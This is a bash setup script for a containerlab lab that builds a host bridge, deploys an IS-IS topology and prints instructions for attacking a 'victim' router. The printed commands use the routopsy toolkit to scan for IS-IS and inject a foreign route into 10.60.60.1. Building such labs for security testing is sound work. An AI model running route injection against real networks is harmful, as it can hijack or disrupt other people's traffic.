#!/usr/bin/env bash
# Create the host bridge for the segment, put the host on it, deploy the lab.
set -euo pipefail
BRIDGE=clabisis
HOST_IP=10.60.60.254/24
cd "$(dirname "$0")"
if ! ip link show "$BRIDGE" >/dev/null 2>&1; then sudo ip link add "$BRIDGE" type bridge; fi
sudo ip link set "$BRIDGE" up
sudo ip addr replace "$HOST_IP" dev "$BRIDGE"
sudo containerlab deploy -t isis.clab.yml
cat <<MSG

Lab up. Victim speaks isis on 10.60.60.1. Attack from the host (routopsy-toolkit/):
  sudo .venv/bin/python main.py --interface clabisis --protocol isis --scan --scan-timeout 20
  sudo .venv/bin/python main.py --interface clabisis --protocol isis --inject 10.88.88.0/24 --target 10.60.60.1
Tear down: ./destroy.sh
MSG
